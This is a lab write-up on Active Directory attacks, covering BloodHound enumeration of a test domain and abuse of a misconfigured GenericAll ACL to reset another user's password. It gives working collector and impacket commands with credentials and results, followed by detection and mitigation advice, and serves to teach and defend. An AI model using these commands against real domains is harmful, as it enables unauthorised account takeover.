# 05 - BloodHound Enumeration & ACL Abuse

## What It Exploits
Active Directory permissions (ACLs) can be misconfigured to grant one account excessive control over another — for example, a helpdesk account given "GenericAll" rights over a regular user for password-reset purposes, without realizing this grants **full control** of that account, including the ability to reset its password without ever knowing the original. BloodHound maps these relationships across the entire domain automatically, turning what would take hours of manual `dsacls`/PowerShell auditing into a visual graph.

## Prerequisites
- Any valid low-privilege domain credentials, to run the BloodHound collector (`alice.jones`)
- BloodHound CE + Neo4j running locally on the attacker machine
- A genuine ACL misconfiguration to discover (in this lab, `helpdesk.tom` was granted GenericAll over `alice.jones` to simulate a common real-world helpdesk-account misconfiguration)

## Attack Steps

### 1. Collect AD data with BloodHound's Python collector
```bash
python3 -m bloodhound -u alice.jones -p 'Password@123' -d corp.local -ns 192.168.56.10 -c All
```
This authenticates as a normal domain user and pulls users, groups, computers, sessions, and ACLs via LDAP — no elevated privileges required to enumerate.

### 2. Load the data into BloodHound
Started Neo4j and the BloodHound web UI locally, then uploaded the generated `.json` files via **Quick Upload**.

### 3. Query for attack paths
Used the **Pathfinding** tab to search `helpdesk.tom` → `alice.jones`, revealing a single-hop `GenericAll` edge — confirming Tom has full control over Alice's account.

### 4. Exploit the discovered ACL: reset Alice's password as Tom
```bash
impacket-changepasswd corp.local/alice.jones@192.168.56.10 -newpass 'Hacked123!' -altuser corp.local/helpdesk.tom -altpass 'Password@123' -reset
```
Result: `Password was changed successfully.` — Tom reset Alice's password without ever knowing her original credentials, using only the GenericAll right BloodHound identified.

### 5. Confirm full account takeover
Authenticated as Alice using the newly-set password:
```bash
impacket-GetUserSPNs corp.local/alice.jones:'Hacked123!' -dc-ip 192.168.56.10
```
Successful authentication confirms complete control was achieved over `alice.jones`'s account via the abused ACL.

## Screenshots
![Retriving_DC_Details_Using_Bloodhound_as_json](../../screenshots/SC_14-Bloodhound_Python_json.png)
![BloodHound graph showing GenericAll edge, helpdesk.tom to alice.jones](../../screenshots/SC_15-Bloodhound_Link_Tree.png)
![Password reset succeeded via GenericAll abuse](../../screenshots/SC_16-Password_Change.png)

## Impact
A misconfigured ACL granted `helpdesk.tom` — a normal, non-administrative account — full control over `alice.jones`, including the ability to silently reset her password. In a real environment, this kind of over-permissioning is extremely common (often set up for legitimate helpdesk password-reset workflows without properly scoping the permission), and BloodHound makes it trivial to discover at scale across thousands of objects — something manual auditing would almost never catch.

## Detection
- **Event ID 4738** (a user account was changed) on the target account, correlated with the actor performing the change not being that same user or a designated admin.
- Regular ACL audits comparing actual permissions against an intended baseline (e.g., using BloodHound defensively, or tools like `dsacls`) can catch over-permissioned accounts before they're abused.
- Monitor for password resets performed by non-Tier-0/non-designated-admin accounts, especially against users outside their normal scope.

## Mitigation
- Apply least-privilege ACLs — scope helpdesk/delegated permissions to specific, narrow rights (e.g., "Reset Password" only) rather than broad grants like GenericAll or GenericWrite.
- Regularly run BloodHound (or equivalent) defensively against your own domain to catch unintended attack paths before an attacker does.
- Tier your administrative model (Tier 0/1/2) so that control over sensitive accounts is never delegated to lower-tier support accounts.
